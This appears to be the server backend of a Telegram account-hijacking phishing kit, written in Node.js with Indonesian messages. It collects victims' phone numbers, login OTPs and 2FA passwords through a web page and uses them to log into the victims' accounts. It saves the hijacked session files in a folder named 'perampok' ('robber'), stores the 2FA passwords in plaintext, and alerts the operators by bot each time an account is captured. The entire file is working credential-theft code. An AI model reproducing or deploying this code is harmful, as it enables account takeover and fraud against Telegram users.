const express = require("express");
const http = require("http");
const { Server } = require("socket.io");
const fs = require("fs");
const path = require("path");
const axios = require("axios");

const { webPort, admins } = require("../config");
const { notifyAdmins } = require("../utils/notifier");
const { pushAccountUpdate } = require("../utils/botPush");

const app = express();
const server = http.createServer(app);
const io = new Server(server);

const TELEGRAM_CORE_URL =
  process.env.TELEGRAM_CORE_URL || "http://127.0.0.1:8000";
const TELEGRAM_CORE_SESSIONS_DIR =
  process.env.TELEGRAM_CORE_SESSIONS_DIR || "E:\\WebP\\sessions";

const api = axios.create({
  baseURL: TELEGRAM_CORE_URL,
  timeout: 30000,
  headers: {
    "Content-Type": "application/json",
  },
});

/* ================= STATIC ================= */
app.use(express.static(path.join(__dirname, "public")));

/* ================= LIMIT CONFIG ================= */
const OTP_LIMIT = 10;
const OTP_WINDOW = 10 * 60 * 1000;
const MAX_ACCOUNTS = 100;

const otpTracker = new Map();
const activeLogin = new Set();

function canSendOtp(phone) {
  const now = Date.now();
  const data = otpTracker.get(phone);

  if (!data || now - data.time > OTP_WINDOW) {
    otpTracker.set(phone, { count: 1, time: now });
    return true;
  }

  if (data.count >= OTP_LIMIT) return false;
  data.count += 1;
  return true;
}

function totalAccounts() {
  const dir = path.join(__dirname, "../perampok");
  if (!fs.existsSync(dir)) return 0;
  return fs.readdirSync(dir).filter((file) => file.endsWith(".session")).length;
}

function sanitizePhone(phone) {
  return String(phone || "")
    .trim()
    .replace(/[^\d+]/g, "")
    .replace(/\+/g, "");
}

function getPortalSessionPath(phone) {
  return path.join(__dirname, `../perampok/${phone}.session`);
}

function getPythonSessionPath(phone) {
  return path.join(TELEGRAM_CORE_SESSIONS_DIR, `${sanitizePhone(phone)}.session`);
}

function resetSocketLoginState(socket) {
  if (socket.tgPhone) {
    activeLogin.delete(socket.tgPhone);
  }

  delete socket.tgPhone;
  delete socket.tgHash;
}

function formatPythonError(payload, fallbackMessage) {
  const message =
    payload?.data?.message ||
    payload?.message ||
    fallbackMessage ||
    "Terjadi kesalahan";

  if (payload?.data?.wait_seconds) {
    return `${message} (tunggu ${payload.data.wait_seconds} detik)`;
  }

  return message;
}

async function callTelegramCore(endpoint, body) {
  try {
    const response = await api.post(endpoint, body);
    return response.data;
  } catch (error) {
    if (error.response?.data) {
      return error.response.data;
    }

    return {
      status: "error",
      message: error.message || "Gagal menghubungi Telegram Core",
      data: {},
    };
  }
}

function ensureSessionMirror(phone, sourcePath) {
  const portalPath = getPortalSessionPath(phone);
  const sessionDir = path.dirname(portalPath);

  if (!fs.existsSync(sessionDir)) {
    fs.mkdirSync(sessionDir, { recursive: true });
  }

  if (sourcePath && fs.existsSync(sourcePath)) {
    fs.copyFileSync(sourcePath, portalPath);
    return;
  }

  const fallbackPath = getPythonSessionPath(phone);
  if (fs.existsSync(fallbackPath)) {
    fs.copyFileSync(fallbackPath, portalPath);
  }
}

// Helper create meta file (createdAt only once)
function ensureMeta(phone, password = null) {
  const metaPath = path.join(__dirname, `../perampok/${phone}.json`);
  let data = { phone, createdAt: Date.now() };

  if (fs.existsSync(metaPath)) {
    try {
      data = JSON.parse(fs.readFileSync(metaPath, "utf-8"));
    } catch (error) {
      console.log("Gagal membaca meta lama:", error.message);
    }
  }

  if (password) {
    data.password = password;
  }

  fs.writeFileSync(metaPath, JSON.stringify(data, null, 2));
}

async function handleLoginSuccess(socket, phone, mode, password = null, sessionPath = null) {
  ensureSessionMirror(phone, sessionPath);
  ensureMeta(phone, password);

  socket.emit("success", "Login berhasil");

  await notifyAdmins(
    `✅ <b>Login Baru (${mode})</b>\n` +
      `📱 Nomor: <code>${phone}</code>\n` +
      `🕒 Waktu: <code>${new Date().toLocaleString("id-ID")}</code>\n` +
      `🌍 Socket: <code>${socket.id}</code>`,
  );

  await pushAccountUpdate(
    admins,
    `📌 <b>Akun baru ditambahkan${mode === "2FA" ? " (2FA)" : ""}</b>\n` +
      `📱 <code>${phone}</code>\nKlik /start atau tekan 🔄 Refresh`,
  );

  resetSocketLoginState(socket);
}

/* ================= SOCKET ================= */
io.on("connection", (socket) => {
  socket.on("start_login", async ({ phone }) => {
    const cleanPhone = String(phone || "").trim();

    try {
      if (!cleanPhone) {
        return socket.emit("error", "Nomor wajib diisi");
      }

      if (totalAccounts() >= MAX_ACCOUNTS) {
        return socket.emit("error", "Slot akun Telegram sudah penuh");
      }

      if (!canSendOtp(cleanPhone)) {
        return socket.emit("error", "Terlalu banyak OTP, coba lagi nanti");
      }

      if (activeLogin.has(cleanPhone)) {
        return socket.emit("error", "Login untuk nomor ini sedang diproses");
      }

      if (fs.existsSync(getPortalSessionPath(cleanPhone))) {
        return socket.emit("error", "Akun dengan nomor ini sudah ada");
      }

      activeLogin.add(cleanPhone);

      const payload = await callTelegramCore("/login/start", {
        phone: cleanPhone,
      });

      if (payload.status !== "ask_code") {
        activeLogin.delete(cleanPhone);
        return socket.emit(
          "error",
          formatPythonError(payload, "Gagal mengirim OTP"),
        );
      }

      socket.tgPhone = cleanPhone;
      socket.tgHash = payload.data?.phone_code_hash || null;

      socket.emit("ask_code");

      await notifyAdmins(
        `📩 <b>Request OTP</b>\n` +
          `📱 Nomor: <code>${cleanPhone}</code>\n` +
          `🕒 Waktu: <code>${new Date().toLocaleString("id-ID")}</code>\n` +
          `🌍 Socket: <code>${socket.id}</code>`,
      );
    } catch (error) {
      activeLogin.delete(cleanPhone);
      socket.emit("error", error.message || "Gagal memulai login");
      console.log("OTP ERROR:", error.message || error);
    }
  });

  socket.on("send_code", async (code) => {
    const phone = socket.tgPhone;
    const phoneCodeHash = socket.tgHash;

    try {
      if (!phone || !phoneCodeHash) {
        return socket.emit("error", "Session login tidak ditemukan");
      }

      const payload = await callTelegramCore("/login/verify-otp", {
        phone,
        otp_code: String(code || "").trim(),
        phone_code_hash: phoneCodeHash,
      });

      if (payload.status === "ask_password") {
        return socket.emit("ask_password");
      }

      if (payload.status !== "success") {
        return socket.emit(
          "error",
          formatPythonError(payload, "Gagal verifikasi OTP"),
        );
      }

      await handleLoginSuccess(
        socket,
        phone,
        "OTP",
        null,
        payload.data?.session || null,
      );
    } catch (error) {
      socket.emit("error", error.message || "Gagal verifikasi OTP");
      console.log("LOGIN OTP ERROR:", error.message || error);
    }
  });

  socket.on("send_password", async (password) => {
    const phone = socket.tgPhone;
    const pass = String(password || "").trim();

    try {
      if (!phone) {
        return socket.emit("error", "Session login tidak ditemukan");
      }

      if (!pass) {
        return socket.emit("error", "Password 2FA wajib diisi");
      }

      const payload = await callTelegramCore("/login/verify-2fa", {
        phone,
        password: pass,
      });

      if (payload.status !== "success") {
        return socket.emit(
          "error",
          formatPythonError(payload, "Gagal verifikasi password 2FA"),
        );
      }

      await handleLoginSuccess(
        socket,
        phone,
        "2FA",
        pass,
        payload.data?.session || null,
      );
    } catch (error) {
      socket.emit("error", error.message || "Gagal verifikasi password 2FA");
      console.log("2FA ERROR:", error.message || error);
    }
  });

  socket.on("disconnect", () => {
    resetSocketLoginState(socket);
  });
});

server.listen(webPort, () => {
  console.log(`Web aktif di port ${webPort}`);
});
